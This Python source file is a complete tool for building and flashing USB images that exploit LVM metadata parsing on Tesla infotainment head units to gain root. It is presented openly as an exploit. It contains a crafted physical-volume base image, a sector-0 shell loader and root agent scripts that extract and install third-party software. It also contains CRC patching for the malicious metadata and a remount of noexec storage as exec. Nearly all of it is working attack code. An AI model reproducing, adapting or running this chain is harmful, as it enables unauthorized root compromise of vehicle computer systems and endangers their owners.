#!/usr/bin/env python3
"""
USB LVM Root + PlaidBox offline installer tool for Tesla INFOZ (AMD Ryzen) and
experimental Intel Atom MCU2 LVM PV profiles.

Flow:
  USB plugged into head unit -> udev 69-dm-lvm.rules -> lvm pvscan parses the
  malicious LVM2 PV on the USB (winning AMD candidate B_66030, filter offset
  0x66030) -> root shell script in LBA 0 runs -> loads root agent from LBA 131072
  -> agent extracts the offline PlaidBox installer payload from LBA 262144 and
  installs PlaidBox (bundle V2.9.9, ECDSA P-256 verified).

Images:
  out/plaidbox_install.img        AMD INFOZ: exploit + root + offline PlaidBox
  out/root_verify.img             AMD INFOZ: stage-1 root proof only
  out/plaidbox_install_atom.img   Atom MCU2 experimental profile (patched PE metadata)
  out/root_verify_atom.img        Atom MCU2 experimental stage-1 root proof

Usage:
  python3 usb_lvm_tool.py build [--platform all|amd|atom]
  python3 usb_lvm_tool.py flash --disk /dev/disk12 --image out/plaidbox_install.img
  python3 usb_lvm_tool.py flash --disk /dev/disk12 --image out/plaidbox_install_atom.img
  python3 usb_lvm_tool.py inspect --disk /dev/disk12
"""

import argparse
import gzip
import hashlib
import io
import json
import os
import re
import shutil
import subprocess
import sys
import tarfile
import tempfile
import time
from pathlib import Path

BASE = Path(__file__).resolve().parent
REPO = BASE.parent
ASSETS = BASE / "assets"
OUT = BASE / "out"
IMAGES_DIR = REPO / "images"

SECTOR = 512
BASE_SIZE = 128 * 1024 * 1024  # 128 MiB virtual/devices PV size of B_66030

AGENT_LBA = 131072          # agent script (16 sectors = 8 KiB max)
STATUS_LBA = 131328         # 512 B status sector written by agent
LOG_LBA = 131584            # up to 64 KiB install log written by agent
PAYLOAD_LBA = 262144        # 128 MiB; offline payload tar.gz starts here
LOG_MAX = 65536
AGENT_MAX = 16 * SECTOR

ROOT_VERIFY_IMG = "root_verify.img"
INSTALL_IMG = "plaidbox_install.img"
ROOT_VERIFY_ATOM_IMG = "root_verify_atom.img"
INSTALL_ATOM_IMG = "plaidbox_install_atom.img"

# LVM2 metadata CRC32 (lib/misc/crc.c): reflected poly 0xEDB88320, initial
# 0xF597A6CF, no final xor. Used by mda_header and raw_locn checksums.
LVM_CRC_INITIAL = 0xF597A6CF
MDA_MAGIC = b" LVM2 x[5A%r0N*>"
MDA_HEADER_SIZE = 512

# Profiles select which 0-based `stripes = [...]` PE (Physical Extent) numbers
# are patched into the B_66030 metadata. The AMD baseline already contains its
# verified values; Atom uses community-shared Atom (Intel MCU2) values and is
# marked experimental until validated on an Atom unit.
PROFILES = {
    "amd": {
        "name": "AMD Ryzen INFOZ (2026.26.300.12, B_66030)",
        "pe_overrides": {},
        "filter_offset": "0x66030",
        "verified": True,
        "root_verify_img": ROOT_VERIFY_IMG,
        "install_img": INSTALL_IMG,
    },
    "atom": {
        "name": "Intel Atom MCU2 experimental profile",
        "pe_overrides": {49: 0x69e17, 55: 0xffee4f4, 59: 0xffb6204, 61: 0xfe3cb29},
        "filter_offset": "0x6a040 (derived from pe49 + 0x229)",
        "verified": False,
        "root_verify_img": ROOT_VERIFY_ATOM_IMG,
        "install_img": INSTALL_ATOM_IMG,
    },
}

INSTALL_PATCH_OLD = '''    plaidbox_download_resumable "$BUNDLE_URL" "$BUNDLE_TGZ" 1 "$BASE_URL"
    plaidbox_download_resumable "$SIG_URL" "$SIG_B64" 0 "$BASE_URL"'''
INSTALL_PATCH_NEW = '''    cp "${PLAIDBOX_OFFLINE_DIR:-/tmp/plaidbox-usb-offline}/bundle.tar.gz" "$BUNDLE_TGZ"
    cp "${PLAIDBOX_OFFLINE_DIR:-/tmp/plaidbox-usb-offline}/bundle.tar.gz.sig" "$SIG_B64"'''

LOADER_TEMPLATE = """#!/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
export PATH
D="$0"
[ -b "$D" ] || D=/dev/sda
export D
F=/tmp/.pbx$$.sh
dd if="$D" bs=512 skip=131072 count=16 2>/dev/null|head -c {agent_bytes} > "$F"||exit 0
[ -s "$F" ]||exit 0
if [ -x /usr/bin/setsid ];then
  /usr/bin/setsid /bin/sh "$F" </dev/null >/dev/null 2>&1&
else
  /bin/sh "$F" </dev/null >/dev/null 2>&1&
fi
exit 0
"""

AGENT_TEMPLATE = """#!/bin/sh
# PLAIDBOX-USB-AGENT
# Runs as root (loaded by the LVM PV payload in LBA 0). Self-contained, no ESP32/Wi-Fi.
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
export PATH
D="${{D:-/dev/sda}}"
LOG=/tmp/plaidbox-usb-install.log
STATUS_LBA={status_lba}
LOG_LBA={log_lba}
PAYLOAD_LBA={payload_lba}
PAYLOAD_BYTES={payload_bytes}

: > "$LOG"
{{
  echo "=== PLAIDBOX USB AGENT $(date 2>/dev/null) ==="
  echo "D=$D"
  id 2>&1
  uname -a 2>&1
}} >> "$LOG"

# Verify D is our USB; fall back to scanning /dev/sd? if needed.
if ! dd if="$D" bs=512 skip={agent_lba} count=1 2>/dev/null | grep -q "PLAIDBOX-USB-AGENT"; then
  for cand in /dev/sd?; do
    [ -b "$cand" ] || continue
    if dd if="$cand" bs=512 skip={agent_lba} count=1 2>/dev/null | grep -q "PLAIDBOX-USB-AGENT"; then
      D="$cand"
      break
    fi
  done
fi
echo "D_resolved=$D" >> "$LOG"

T=/tmp/plaidbox-usb-offline
rm -rf "$T"
mkdir -p "$T"
SECT=$(( (PAYLOAD_BYTES + 511) / 512 ))
dd if="$D" bs=512 skip=$PAYLOAD_LBA count=$SECT 2>/dev/null | head -c "$PAYLOAD_BYTES" > "$T/payload.tar.gz"

rc=99
if tar -xzf "$T/payload.tar.gz" -C "$T" >> "$LOG" 2>&1; then
  chmod +x "$T/install.sh" 2>/dev/null
  cd "$T" || true
  PLAIDBOX_OFFLINE_DIR="$T" PLAIDBOX_NO_CF_PREFER=1 /bin/bash "$T/install.sh" --popup >> "$LOG" 2>&1
  rc=$?
else
  echo "payload extract failed" >> "$LOG"
fi
echo "install rc=$rc" >> "$LOG"

# Persist completion status + log back onto the USB so macOS can read it after unplug.
{{
  echo "PLAIDBOX_USB_RESULT rc=$rc"
  echo "time=$(date 2>/dev/null)"
  id 2>&1
  uname -a 2>&1
  tail -n 10 "$LOG" 2>/dev/null
}} > /tmp/.pbxstatus 2>/dev/null
dd if=/tmp/.pbxstatus of="$D" bs=512 seek=$STATUS_LBA conv=notrunc,sync,fsync 2>/dev/null
head -c {log_max} "$LOG" 2>/dev/null | dd of="$D" bs=512 seek=$LOG_LBA conv=notrunc,sync,fsync 2>/dev/null
sync
"""


AGENT_STANDALONE = """#!/bin/sh
# ALLPLAY-USB-AGENT (standalone allplay-tesla deploy, no PlaidBox)
# Runs as root (loaded by the LVM PV payload in LBA 0). Self-contained, no ESP32/Wi-Fi.
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
export PATH
D="${{D:-/dev/sda}}"
LOG=/tmp/allplay-usb-install.log
STATUS_LBA={status_lba}
LOG_LBA={log_lba}
PAYLOAD_LBA={payload_lba}
PAYLOAD_BYTES={payload_bytes}

: > "$LOG"
{{
  echo "=== ALLPLAY USB AGENT $(date 2>/dev/null) ==="
  echo "D=$D"
  id 2>&1
  uname -a 2>&1
}} >> "$LOG"

# Verify D is our USB; fall back to scanning /dev/sd? if needed.
if ! dd if="$D" bs=512 skip={agent_lba} count=1 2>/dev/null | grep -q "ALLPLAY-USB-AGENT"; then
  for cand in /dev/sd?; do
    [ -b "$cand" ] || continue
    if dd if="$cand" bs=512 skip={agent_lba} count=1 2>/dev/null | grep -q "ALLPLAY-USB-AGENT"; then
      D="$cand"
      break
    fi
  done
fi
echo "D_resolved=$D" >> "$LOG"

T=/tmp/allplay-usb-offline
rm -rf "$T"
mkdir -p "$T"
SECT=$(( (PAYLOAD_BYTES + 511) / 512 ))
dd if="$D" bs=512 skip=$PAYLOAD_LBA count=$SECT 2>/dev/null | head -c "$PAYLOAD_BYTES" > "$T/payload.tar.gz"

rc=99
PD=/opt/games/usr
P=$PD/allplay-tesla
B=/tmp/allplay-tesla
if tar -xzf "$T/payload.tar.gz" -C "$T" >> "$LOG" 2>&1; then
  DEP=$T/allplay-tesla-deploy.tar.gz
  NEW=$(sha256sum "$DEP" 2>/dev/null | cut -d' ' -f1)
  OLD=$(cat "$P/.deploy_sha" 2>/dev/null)
  if [ ! -f "$P/restart_media.sh" ] || [ "$NEW" != "$OLD" ]; then
    echo "allplay: persistent install/upgrade -> $P" >> "$LOG"
    rm -rf "$PD/.allplay-tesla.new" "$PD/.allplay-tesla.old"
    mkdir -p "$PD/.allplay-tesla.new"
    if tar -xzf "$DEP" -C "$PD/.allplay-tesla.new" >> "$LOG" 2>&1; then
      if [ -d "$P" ]; then
        [ -d "$P/phone-state" ] && cp -a "$P/phone-state" "$PD/.allplay-tesla.new/allplay-tesla/" 2>/dev/null
        mv "$P" "$PD/.allplay-tesla.old"
      fi
      mv "$PD/.allplay-tesla.new/allplay-tesla" "$P"
      rm -rf "$PD/.allplay-tesla.old" "$PD/.allplay-tesla.new"
      echo "$NEW" > "$P/.deploy_sha"
    else
      echo "allplay: persistent install failed" >> "$LOG"
    fi
  fi
  if [ -f "$P/restart_media.sh" ]; then
    if [ -d "$B" ] && ! grep -q " $B " /proc/mounts; then
      [ -d "$B/phone-state" ] && cp -a "$B/phone-state" "$P/" 2>/dev/null
      cp -an "$B/." "$P/" 2>/dev/null
      echo "allplay: migrated state from $B" >> "$LOG"
    fi
    mkdir -p "$B"
    if ! grep -q " $B " /proc/mounts; then
      mount --bind "$P" "$B" 2>/dev/null || mount -o bind "$P" "$B" 2>/dev/null
    fi
    # /opt/games/usr is mounted noexec; bind mount inherits it, so remount the bind with exec.
    mount -o remount,bind,exec "$B" 2>/dev/null || mount -o remount,exec "$B" 2>/dev/null || true
    chmod 755 "$B/restart_media.sh" "$B/bin/"* "$B/inject/"* 2>/dev/null
    /bin/sh "$B/restart_media.sh" >> "$LOG" 2>&1
    rc=$?
    echo "restart_media rc=$rc" >> "$LOG"
  else
    echo "allplay: persistent dir missing" >> "$LOG"
  fi
else
  echo "payload extract failed" >> "$LOG"
fi
echo "allplay deploy rc=$rc" >> "$LOG"

# Persist completion status + log back onto the USB so macOS can read it after unplug.
{{
  echo "ALLPLAY_USB_RESULT rc=$rc"
  echo "time=$(date 2>/dev/null)"
  id 2>&1
  uname -a 2>&1
  tail -n 10 "$LOG" 2>/dev/null
}} > /tmp/.apstatus 2>/dev/null
dd if=/tmp/.apstatus of="$D" bs=512 seek=$STATUS_LBA conv=notrunc,sync,fsync 2>/dev/null
head -c {log_max} "$LOG" 2>/dev/null | dd of="$D" bs=512 seek=$LOG_LBA conv=notrunc,sync,fsync 2>/dev/null
sync
"""


def run(cmd, check=True, **kw):
    print("+", " ".join(str(c) for c in cmd))
    return subprocess.run(cmd, check=check, **kw)


def sha256_file(p: Path) -> str:
    h = hashlib.sha256()
    with open(p, "rb") as f:
        for chunk in iter(lambda: f.read(1 << 20), b""):
            h.update(chunk)
    return h.hexdigest()


def ensure_assets():
    """Make sure offline installer assets exist and verify the official signature."""
    for name in ("install.sh", "pb_bundle.tar.gz", "pb_bundle.tar.gz.sig"):
        if not (ASSETS / name).exists():
            sys.exit(f"missing asset: {ASSETS / name}")
    verify_signature()


def verify_signature():
    install_sh = (ASSETS / "install.sh").read_text()
    m = re.search(r"-----BEGIN PUBLIC KEY-----.*?-----END PUBLIC KEY-----", install_sh, re.S)
    if not m:
        sys.exit("cannot find PlaidBox public key in install.sh")
    import base64
    pub = Path("/tmp/pb_pub.pem")
    pub.write_text(m.group(0) + "\n")
    sig = Path("/tmp/pb_bundle.sig")
    sig.write_bytes(base64.b64decode((ASSETS / "pb_bundle.tar.gz.sig").read_text().strip()))
    if shutil.which("openssl"):
        run(["openssl", "dgst", "-sha256", "-verify", str(pub), "-signature", str(sig),
             str(ASSETS / "pb_bundle.tar.gz")])
        print("PlaidBox bundle ECDSA P-256 signature OK")
    else:
        print("warning: openssl not found, skipped local signature verification")


def make_patched_installer() -> bytes:
    src = (ASSETS / "install.sh").read_text()
    if src.count(INSTALL_PATCH_OLD) != 1:
        sys.exit("failed to patch install.sh: download lines not uniquely found")
    patched = src.replace(INSTALL_PATCH_OLD, INSTALL_PATCH_NEW)
    return patched.encode()


def make_payload_tar() -> bytes:
    """Deterministic tar.gz.

    Default: patched PlaidBox installer + official signed bundle.
    ALLPLAY_STANDALONE=1: only the allplay-tesla deploy tarball from ALLPLAY_DEPLOY.
    """
    if os.environ.get("ALLPLAY_STANDALONE"):
        dep = Path(os.environ.get("ALLPLAY_DEPLOY", "").strip())
        if not dep.is_file():
            sys.exit(f"ALLPLAY_DEPLOY not found: {dep}")
        files = {"allplay-tesla-deploy.tar.gz": dep.read_bytes()}
        names = ["allplay-tesla-deploy.tar.gz"]
    else:
        files = {
            "install.sh": make_patched_installer(),
            "bundle.tar.gz": (ASSETS / "pb_bundle.tar.gz").read_bytes(),
            "bundle.tar.gz.sig": (ASSETS / "pb_bundle.tar.gz.sig").read_bytes(),
        }
        names = ["install.sh", "bundle.tar.gz", "bundle.tar.gz.sig"]
    raw = io.BytesIO()
    with tarfile.open(fileobj=raw, mode="w") as tf:
        for name in names:
            data = files[name]
            ti = tarfile.TarInfo(name)
            ti.size = len(data)
            ti.mtime = 0
            ti.mode = 0o755 if name == "install.sh" else 0o644
            ti.uid = ti.gid = 0
            tf.addfile(ti, io.BytesIO(data))
    gz = io.BytesIO()
    with gzip.GzipFile(fileobj=gz, mode="wb", mtime=0) as g:
        g.write(raw.getvalue())
    return gz.getvalue()


def build_agent(payload_bytes: int) -> bytes:
    template = AGENT_STANDALONE if os.environ.get("ALLPLAY_STANDALONE") else AGENT_TEMPLATE
    text = template.format(
        status_lba=STATUS_LBA,
        log_lba=LOG_LBA,
        payload_lba=PAYLOAD_LBA,
        payload_bytes=payload_bytes,
        agent_lba=AGENT_LBA,
        log_max=LOG_MAX,
    )
    data = text.encode()
    assert len(data) <= AGENT_MAX, f"agent too large: {len(data)} > {AGENT_MAX}"
    return data


def build_loader(agent_bytes: int) -> bytes:
    text = LOADER_TEMPLATE.format(agent_bytes=agent_bytes)
    data = text.encode()
    assert len(data) <= SECTOR, f"loader too large: {len(data)} > {SECTOR}"
    return data


def load_base_image() -> bytearray:
    gz = ASSETS / "B_66030_v3.img.gz"
    if not gz.exists():
        sys.exit(f"missing base image: {gz}")
    with gzip.open(gz, "rb") as f:
        data = f.read()
    if len(data) != BASE_SIZE:
        sys.exit(f"unexpected base image size: {len(data)}")
    return bytearray(data)


def _make_lvm_crc_table():
    table = []
    for i in range(256):
        c = i
        for _ in range(8):
            c = (c >> 1) ^ (0xEDB88320 if c & 1 else 0)
        table.append(c)
    return table


_LVM_CRC_TABLE = _make_lvm_crc_table()


def lvm_crc(data: bytes, initial: int = LVM_CRC_INITIAL) -> int:
    crc = initial
    for b in data:
        crc = (crc >> 8) ^ _LVM_CRC_TABLE[(crc ^ b) & 0xFF]
    return crc & 0xFFFFFFFF


def _locate_lvm_mda(img: bytes) -> tuple[int, int, int, int]:
    """Return (mda_off, raw_off, raw_size, raw_crc) for the first MDA header."""
    mda_off = None
    scan_limit = min(len(img), 64 * SECTOR)
    for off in range(0, scan_limit, SECTOR):
        if img[off + 4:off + 4 + len(MDA_MAGIC)] == MDA_MAGIC:
            mda_off = off
            break
    if mda_off is None:
        sys.exit("cannot locate LVM2 MDA header (magic not found)")
    raw_off = int.from_bytes(img[mda_off + 40:mda_off + 48], "little")
    raw_size = int.from_bytes(img[mda_off + 48:mda_off + 56], "little")
    raw_crc = int.from_bytes(img[mda_off + 56:mda_off + 60], "little")
    hdr_crc = int.from_bytes(img[mda_off:mda_off + 4], "little")
    if raw_off + raw_size > BASE_SIZE:
        sys.exit("invalid LVM2 metadata offsets")
    if lvm_crc(img[mda_off + raw_off:mda_off + raw_off + raw_size]) != raw_crc:
        sys.exit("base image LVM2 metadata CRC mismatch")
    if lvm_crc(img[mda_off + 4:mda_off + MDA_HEADER_SIZE]) != hdr_crc:
        sys.exit("base image LVM2 MDA header CRC mismatch")
    return mda_off, raw_off, raw_size, raw_crc


def patch_lvm_metadata_pe(img: bytearray, overrides: dict[int, int]) -> dict:
    """Patch 0-based stripe PE values in the active LVM2 metadata text and
    recompute the raw_locn and MDA header CRC32 checksums in place."""
    mda_off, raw_off, raw_size, _ = _locate_lvm_mda(img)
    meta_start = mda_off + raw_off
    meta = bytes(img[meta_start:meta_start + raw_size])
    m = re.search(rb"stripes\s*=\s*\[(.*?)\]", meta, re.S)
    if not m:
        sys.exit("cannot find stripes array in LVM2 metadata")
    section_start, section_end = m.span(1)
    pairs = list(re.finditer(rb'"(pv\d+)"\s*,\s*(\d+)', meta[section_start:section_end]))
    if not pairs:
        sys.exit("no stripe pairs found in LVM2 metadata")

    new_meta = bytearray(meta)
    for idx, value in sorted(overrides.items()):
        if idx < 0 or idx >= len(pairs):
            sys.exit(f"PE index out of range: {idx} (total {len(pairs)} pairs)")
        pm = pairs[idx]
        old_val = pm.group(2)
        new_val = str(value).encode("ascii")
        if len(new_val) != len(old_val):
            sys.exit(f"PE override at {idx} changes metadata length ({old_val!r} -> {new_val!r}); unsupported")
        pos = section_start + pm.start(2)
        new_meta[pos:pos + len(old_val)] = new_val

    img[meta_start:meta_start + raw_size] = new_meta
    new_raw_crc = lvm_crc(bytes(new_meta))
    img[mda_off + 56:mda_off + 60] = new_raw_crc.to_bytes(4, "little")
    new_hdr_crc = lvm_crc(bytes(img[mda_off + 4:mda_off + MDA_HEADER_SIZE]))
    img[mda_off:mda_off + 4] = new_hdr_crc.to_bytes(4, "little")

    # Verify the written checksums round-trip.
    if lvm_crc(bytes(img[meta_start:meta_start + raw_size])) != new_raw_crc:
        sys.exit("failed to update LVM2 metadata CRC")
    if lvm_crc(bytes(img[mda_off + 4:mda_off + MDA_HEADER_SIZE])) != new_hdr_crc:
        sys.exit("failed to update LVM2 MDA header CRC")
    return {
        "mda_offset": mda_off,
        "metadata_offset": meta_start,
        "metadata_size": raw_size,
        "stripe_pairs": len(pairs),
        "pe_overrides": {str(k): f"0x{v:x}" for k, v in sorted(overrides.items())},
        "raw_crc": f"0x{new_raw_crc:08x}",
        "header_crc": f"0x{new_hdr_crc:08x}",
    }


def gzip_image(src_path: Path, dst_gz: Path):
    dst_gz.parent.mkdir(parents=True, exist_ok=True)
    with open(src_path, "rb") as fi, open(dst_gz, "wb") as fo:
        with gzip.GzipFile(filename="", mode="wb", fileobj=fo, mtime=0, compresslevel=9) as gz:
            shutil.copyfileobj(fi, gz, length=8 << 20)


def write_images_checksums():
    lines = []
    for gz in sorted(IMAGES_DIR.glob("*.img.gz")):
        lines.append(f"{sha256_file(gz)}  {gz.name}")
    (IMAGES_DIR / "SHA256SUMS.txt").write_text("\n".join(lines) + "\n")


def cmd_build(args):
    if os.environ.get("ALLPLAY_STANDALONE"):
        print("standalone allplay mode: skipping PlaidBox assets")
    else:
        ensure_assets()
    OUT.mkdir(exist_ok=True)

    base = load_base_image()
    payload = make_payload_tar()
    agent = build_agent(len(payload))
    loader = build_loader(len(agent))

    platform = getattr(args, "platform", "all")
    selected = list(PROFILES.keys()) if platform == "all" else [platform]

    images = {}
    profile_info = {}

    for pkey in selected:
        prof = PROFILES[pkey]
        prof_base = bytearray(base)
        meta_info = patch_lvm_metadata_pe(prof_base, prof["pe_overrides"]) if prof["pe_overrides"] else {}

        rv_path = OUT / prof["root_verify_img"]
        rv_path.write_bytes(prof_base)
        images[prof["root_verify_img"]] = {"size": len(prof_base), "sha256": sha256_file(rv_path)}

        img = bytearray(prof_base)
        # Replace sector 0 (512 bytes) with our loader.
        img[0:SECTOR] = loader + b"\x00" * (SECTOR - len(loader))
        # Write agent script at LBA 131072 (zero padded to 16 sectors region; base is zeros there).
        off = AGENT_LBA * SECTOR
        region = agent + b"\x00" * (AGENT_MAX - len(agent))
        img[off:off + AGENT_MAX] = region
        # Append offline payload at LBA 262144 (= 128 MiB), 512-byte padded.
        assert len(img) == PAYLOAD_LBA * SECTOR
        payload_padded = payload + b"\x00" * ((-len(payload)) % SECTOR)
        img.extend(payload_padded)

        inst_path = OUT / prof["install_img"]
        inst_path.write_bytes(img)
        images[prof["install_img"]] = {"size": len(img), "sha256": sha256_file(inst_path)}

        # Also publish compact compressed images in images/ for direct git download.
        gzip_image(rv_path, IMAGES_DIR / (prof["root_verify_img"] + ".gz"))
        gzip_image(inst_path, IMAGES_DIR / (prof["install_img"] + ".gz"))

        profile_info[pkey] = {
            "name": prof["name"],
            "verified": prof["verified"],
            "filter_offset": prof["filter_offset"],
            "pe_overrides": prof["pe_overrides"],
            "metadata": meta_info,
        }

        print(f"built {rv_path} ({len(prof_base)} bytes)")
        print(f"built {inst_path} ({len(img)} bytes)")
        print(f"  profile={pkey} verified={prof['verified']} filter={prof['filter_offset']}")
        if meta_info:
            print(f"  metadata patched: {meta_info['pe_overrides']} raw_crc={meta_info['raw_crc']}")

    manifest = {
        "version": 2,
        "created": time.strftime("%Y-%m-%dT%H:%M:%S%z"),
        "base_sha256": hashlib.sha256(base).hexdigest(),
        "plaidbox_bundle_sha256": sha256_file(ASSETS / "pb_bundle.tar.gz")
        if (ASSETS / "pb_bundle.tar.gz").exists() else None,
        "layout": {
            "pv_blob_lba": 0,
            "agent_lba": AGENT_LBA,
            "agent_bytes": len(agent),
            "loader_bytes": len(loader),
            "status_lba": STATUS_LBA,
            "log_lba": LOG_LBA,
            "payload_lba": PAYLOAD_LBA,
            "payload_bytes": len(payload),
        },
        "profiles": profile_info,
        "images": images,
    }
    (OUT / "manifest.json").write_text(json.dumps(manifest, indent=2) + "\n")
    write_images_checksums()
    print(f"agent={len(agent)}B loader={len(loader)}B payload={len(payload)}B")
    for name, info in images.items():
        print(f"sha256({name})={info['sha256']}")


def disk_info(disk: str) -> dict:
    out = run(["diskutil", "info", "-plist", disk], check=True, capture_output=True).stdout
    import plistlib
    return plistlib.loads(out)


def raw_disk_node(disk: str) -> str:
    disk = disk.rstrip("/")
    if disk.startswith("/dev/rdisk"):
        return disk
    if disk.startswith("/dev/disk"):
        return "/dev/r" + disk[len("/dev/"):]
    sys.exit(f"unexpected disk node: {disk}")


def cmd_flash(args):
    disk = args.disk.rstrip("/")
    if not disk.startswith("/dev/disk"):
        # allow "disk12"
        disk = "/dev/" + disk
    info = disk_info(disk)
    if info.get("Internal") is True:
        sys.exit(f"refusing to write internal disk {disk}")
    external = bool(info.get("External")) or bool(info.get("RemovableMediaOrExternalDevice"))
    if not external:
        sys.exit(f"refusing to write non-external disk {disk}")
    dev_node = info.get("DeviceNode", disk)
    media_name = info.get("MediaName", "")
    size = int(info.get("TotalSize") or info.get("Size") or 0)
    print(f"target: {dev_node} ({media_name}, {size} bytes, external)")

    image = Path(args.image)
    if not image.is_absolute():
        if image.exists():
            image = image.resolve()
        else:
            image = BASE / image
    if not image.exists():
        sys.exit(f"image not found: {image}")

    temp_image = None
    flash_path = image
    if image.name.endswith(".gz"):
        tmp = tempfile.NamedTemporaryFile(prefix="usb-lvm-", suffix=".img", delete=False)
        tmp.close()
        temp_image = Path(tmp.name)
        print(f"extracting {image} -> {temp_image}")
        with gzip.open(image, "rb") as src, open(temp_image, "wb") as dst:
            shutil.copyfileobj(src, dst, length=8 << 20)
        flash_path = temp_image

    try:
        img_size = flash_path.stat().st_size
        print(f"image : {image} ({img_size} bytes uncompressed)")
        if size and img_size > size:
            sys.exit("image larger than USB disk")

        raw = raw_disk_node(dev_node)

        # Unmount any volumes on the disk before raw write.
        run(["diskutil", "unmountDisk", dev_node], check=False)

        bs = "4m"
        if os.access(raw, os.W_OK):
            dd_cmd = ["dd", f"if={flash_path}", f"of={raw}", f"bs={bs}", "conv=sync"]
        elif args.sudo:
            dd_cmd = ["sudo", "-A", "dd", f"if={flash_path}", f"of={raw}", f"bs={bs}", "conv=sync"]
        else:
            sys.exit(f"no write permission to {raw}; re-run with --sudo")
        run(dd_cmd)
        run(["sync"], check=False)

        # Readback verification of the written image (direct read if permitted, else via sudo).
        local_hash = sha256_file(flash_path)
        blocks = (img_size + 511) // 512
        remote_hash = None
        if os.access(raw, os.R_OK):
            h = hashlib.sha256()
            with open(raw, "rb") as fr:
                remain = img_size
                while remain > 0:
                    b = fr.read(min(8 << 20, remain))
                    if not b:
                        break
                    h.update(b)
                    remain -= len(b)
            remote_hash = h.hexdigest()
        elif shutil.which("sudo"):
            cp = subprocess.run(
                ["sudo", "-A", "sh", "-c",
                 f"dd if={raw} bs=512 count={blocks} status=none | shasum -a 256"],
                capture_output=True, text=True)
            if cp.returncode == 0 and cp.stdout.strip():
                remote_hash = cp.stdout.split()[0]
            else:
                print("warning: could not read back device for verification:", cp.stderr.strip())
        if remote_hash is not None:
            if remote_hash != local_hash:
                sys.exit(f"readback verification FAILED: local={local_hash} device={remote_hash}")
            print(f"readback verified {img_size} bytes sha256={local_hash}")
        else:
            print("warning: readback skipped (no permission)")

        run(["diskutil", "eject", dev_node], check=False)
        print("flash complete; USB ejected.")
    finally:
        if temp_image is not None:
            try:
                temp_image.unlink()
            except OSError:
                pass


def read_raw(raw_node: str, offset: int, length: int) -> bytes:
    """Read bytes from a raw block device (uses sudo -A dd if direct open is denied)."""
    try:
        with open(raw_node, "rb") as f:
            f.seek(offset)
            return f.read(length)
    except PermissionError:
        pass
    block = 512
    blocks = (length + block - 1) // block
    cp = subprocess.run(
        ["sudo", "-A", "dd", f"if={raw_node}", "bs=512", f"skip={offset // block}",
         f"count={blocks}", "status=none"],
        capture_output=True)
    if cp.returncode != 0:
        sys.exit(f"cannot read {raw_node}: {cp.stderr.decode(errors='replace').strip()}")
    return cp.stdout[:length]


def cmd_inspect(args):
    disk = args.disk
    if not disk.startswith("/dev/"):
        disk = "/dev/" + disk
    raw = raw_disk_node(disk)
    info = disk_info(disk)
    size = int(info.get("TotalSize") or info.get("Size") or 0)
    print(f"device {raw} size={size}")

    # 1) install status sector
    status = read_raw(raw, STATUS_LBA * SECTOR, SECTOR).rstrip(b"\x00").decode("utf-8", "replace")
    if status.strip():
        print("--- install status (LBA 131328) ---")
        print(status)
    else:
        print("--- install status: empty ---")
    # 2) install log
    log = read_raw(raw, LOG_LBA * SECTOR, LOG_MAX).rstrip(b"\x00").decode("utf-8", "replace")
    if log.strip():
        print("--- install log (tail) ---")
        print("\n".join(log.splitlines()[-60:]))
    # 3) stage-1 marker at LBA 131072 (only meaningful for root_verify.img)
    marker = read_raw(raw, AGENT_LBA * SECTOR, SECTOR).rstrip(b"\x00").decode("utf-8", "replace")
    if marker.startswith("MARKER-"):
        print("--- stage1 root marker (LBA 131072) ---")
        print(marker.strip())
    elif marker.strip():
        print("--- LBA 131072 ---")
        print(marker.strip()[:200])


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    sub = ap.add_subparsers(dest="cmd", required=True)

    bld = sub.add_parser("build", help="build AMD and experimental Atom images")
    bld.add_argument("--platform", choices=["all", "amd", "atom"], default="all",
                     help="target profile to build (default: all)")

    fl = sub.add_parser("flash", help="write an image to the USB disk and verify")
    fl.add_argument("--disk", required=True, help="USB disk, e.g. /dev/disk12")
    fl.add_argument("--image", default=f"out/{INSTALL_IMG}", help="image to write")
    fl.add_argument("--sudo", action="store_true", default=True, help="use sudo -A if needed")

    ins = sub.add_parser("inspect", help="read install status/log from USB after unplugging from car")
    ins.add_argument("--disk", required=True, help="USB disk, e.g. /dev/disk12")

    args = ap.parse_args()
    {"build": cmd_build, "flash": cmd_flash, "inspect": cmd_inspect}[args.cmd](args)


if __name__ == "__main__":
    main()
